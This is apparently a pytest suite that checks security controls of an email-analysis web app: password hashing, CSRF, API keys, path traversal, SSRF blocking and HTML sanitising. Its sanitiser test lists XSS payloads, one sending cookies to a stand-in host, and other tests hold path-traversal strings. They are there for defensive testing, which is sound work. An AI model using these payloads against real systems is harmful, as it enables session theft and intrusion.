"""Security controls, tested as behaviour rather than assumed from the code."""

from __future__ import annotations

import io
from pathlib import Path

import pytest

from app.analyzers.netutils import is_private_host
from app.analyzers.sanitizer import sanitize_html
from app.core.security import (
    generate_api_key,
    hash_api_key,
    hash_password,
    new_csrf_token,
    csrf_matches,
    verify_password,
)
from app.services import storage
from app.core.exceptions import ValidationError
from tests.conftest import upload_and_wait


# ------------------------------------------------------------------ passwords
def test_password_hashes_are_salted():
    first, second = hash_password("SamePassword123"), hash_password("SamePassword123")
    assert first != second
    assert verify_password("SamePassword123", first)
    assert verify_password("SamePassword123", second)


def test_password_hash_is_not_reversible():
    hashed = hash_password("SuperSecret123")
    assert "SuperSecret123" not in hashed
    assert hashed.startswith("$2")


def test_long_passphrases_keep_their_entropy():
    # bcrypt truncates at 72 bytes; the SHA-256 pre-hash means the tail still matters.
    base = "correct horse battery staple " * 4
    assert not verify_password(base + "A", hash_password(base + "B"))


def test_empty_hash_never_verifies():
    assert verify_password("anything", "") is False
    assert verify_password("anything", "not-a-hash") is False


# ------------------------------------------------------------------ csrf
def test_csrf_requires_both_halves_to_match():
    token = new_csrf_token()
    assert csrf_matches(token, token)
    assert not csrf_matches(token, new_csrf_token())
    assert not csrf_matches(None, token)
    assert not csrf_matches(token, None)
    assert not csrf_matches("", "")


# ------------------------------------------------------------------ api keys
def test_api_keys_are_stored_only_as_hashes():
    full, prefix, hashed = generate_api_key()
    assert full.startswith("pgk_")
    assert full.startswith(prefix)
    assert hashed == hash_api_key(full)
    assert full not in hashed
    assert len(hashed) == 64


def test_api_keys_are_unique():
    assert len({generate_api_key()[0] for _ in range(50)}) == 50


# ------------------------------------------------------------------ storage
def test_storage_keys_are_random_not_derived_from_input():
    keys = {storage.new_key("emails", "eml") for _ in range(50)}
    assert len(keys) == 50
    assert all(key.startswith("emails/") for key in keys)


@pytest.mark.parametrize(
    "malicious",
    [
        "emails/../../../etc/passwd",
        "emails/..%2f..%2fetc",
        "../etc/passwd",
        "emails/",
        "emails/.hidden",
        "emails/sub/dir",
        "unknown-bucket/file",
    ],
)
def test_storage_rejects_path_traversal(malicious):
    with pytest.raises((ValidationError, FileNotFoundError)):
        storage.read(malicious)


def test_stored_files_are_not_world_readable_or_executable():
    key = storage.new_key("emails", "eml")
    storage.write(key, b"From: a@b.com\nSubject: t\n\nbody")
    root = storage.storage_root()
    path = root / key
    mode = path.stat().st_mode & 0o777
    assert mode == 0o600, oct(mode)
    assert not mode & 0o111  # no execute bit for anyone
    storage.delete(key)


def test_extension_in_a_storage_key_is_sanitised():
    key = storage.new_key("emails", "../../evil sh")
    assert "/" not in key.split("/", 1)[1]
    assert " " not in key
    assert ".." not in key


# ------------------------------------------------------------------ ssrf guard
@pytest.mark.parametrize(
    "host",
    [
        "localhost", "127.0.0.1", "0.0.0.0", "10.0.0.1", "172.16.0.1", "192.168.1.1",
        "169.254.169.254",         # cloud instance metadata
        "::1", "fc00::1", "fe80::1",
        "db.internal", "svc.local", "host.lan", "app.corp", "gw.home", "x.intranet",
        "api.localhost",
    ],
)
def test_private_and_metadata_targets_are_blocked(host):
    assert is_private_host(host), host


@pytest.mark.parametrize("host", ["example.com", "8.8.8.8", "sub.example.co.uk", "1.1.1.1"])
def test_public_hosts_are_allowed(host):
    assert not is_private_host(host)


def test_empty_host_is_treated_as_unsafe():
    assert is_private_host(None)
    assert is_private_host("")


# ------------------------------------------------------------------ sanitiser
@pytest.mark.parametrize(
    "payload",
    [
        '<img src=x onerror="fetch(`//evil.tk?c=${document.cookie}`)">',
        '<svg/onload=alert(1)>',
        '<a href="javascript&colon;alert(1)">x</a>',
        '<a href="&#106;avascript:alert(1)">x</a>',
        '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
        '<body onload=alert(1)>',
        '<div style="background-image:url(javascript:alert(1))">x</div>',
        '<link rel=stylesheet href="http://evil.tk/x.css">',
        '<base href="http://evil.tk/">',
        '<form action="http://evil.tk"><input name=pw type=password></form>',
        '<object data="data:text/html,<script>alert(1)</script>"></object>',
        '<embed src="http://evil.tk/x.swf">',
        '<meta http-equiv=refresh content="0;url=http://evil.tk">',
        '<template><script>alert(1)</script></template>',
        '<math><mtext><script>alert(1)</script></mtext></math>',
        '<xss style="behavior:url(#default#time2)">x</xss>',
    ],
)
def test_sanitizer_neutralises_known_xss_vectors(payload):
    safe, _ = sanitize_html(payload)
    lowered = safe.lower()
    for forbidden in ("<script", "javascript:", "onerror", "onload", "<iframe", "<object",
                      "<embed", "<base", "<link", "<form", "srcdoc", "behavior", "http-equiv"):
        assert forbidden not in lowered, f"{forbidden!r} survived in {safe!r}"


def test_sanitizer_never_emits_a_remote_resource_url():
    safe, stats = sanitize_html(
        '<img src="https://tracker.evil.tk/pixel.gif"><img srcset="https://evil.tk/2x.png 2x">'
    )
    assert "evil.tk" not in safe
    assert stats["blocked_resources"] >= 1


def test_sanitizer_output_is_bounded():
    safe, _ = sanitize_html("<p>x</p>" * 200_000)
    assert len(safe) <= 400_000


# ------------------------------------------------------------------ uploads
def test_uploaded_attachment_is_never_marked_executable(analyst_client, samples):
    result = upload_and_wait(
        analyst_client, "exe.eml", samples["phishing-docusign-attachment.eml"]
    )
    attachments = analyst_client.get(f"/api/emails/{result['email_id']}/attachments").json()
    assert any(".exe" in a["sanitized_filename"] for a in attachments)

    root = storage.storage_root() / "attachments"
    for path in root.glob("*"):
        assert not path.stat().st_mode & 0o111, f"{path} is executable"


def test_upload_filename_cannot_escape_the_store(analyst_client, samples):
    response = analyst_client.post(
        "/api/emails/upload",
        files={
            "files": (
                "../../../../etc/passwd.eml",
                samples["benign-work-email.eml"],
                "message/rfc822",
            )
        },
    )
    assert response.status_code == 202
    email = analyst_client.get(f"/api/emails/{response.json()[0]['email_id']}").json()
    assert ".." not in (email["original_filename"] or "")
    assert "/" not in (email["original_filename"] or "")


def test_analysis_never_returns_raw_unsanitised_html(analyst_client, samples):
    result = upload_and_wait(analyst_client, "html.eml", samples["phishing-paypal.eml"])
    content = analyst_client.get(f"/api/emails/{result['email_id']}/content").json()
    # The original HTML is available for inspection, but the render path is sanitised.
    assert "style=\"font-size:0px" in (content["html"] or "")
    assert "<script" not in (content["sanitized_html"] or "").lower()
    assert "onclick" not in (content["sanitized_html"] or "").lower()


# ------------------------------------------------------------------ logging & audit
def test_audit_entries_never_carry_message_content(admin_client, analyst_client, samples):
    upload_and_wait(analyst_client, "audit.eml", samples["phishing-paypal.eml"])
    entries = admin_client.get("/api/audit-log", params={"page_size": 100}).json()["items"]
    assert entries
    import json as _json

    serialised = _json.dumps(entries).lower()
    # Body text from the sample must never appear anywhere in the audit trail.
    assert "unauthorized access to your paypal account" not in serialised
    assert "secure-login-verify" not in serialised


def test_error_responses_do_not_leak_internals(analyst_client):
    response = analyst_client.get(f"/api/emails/{'z' * 32}")
    body = response.json()
    assert response.status_code == 404
    assert "Traceback" not in str(body)
    assert "sqlalchemy" not in str(body).lower()
    assert set(body) == {"code", "message", "detail"}
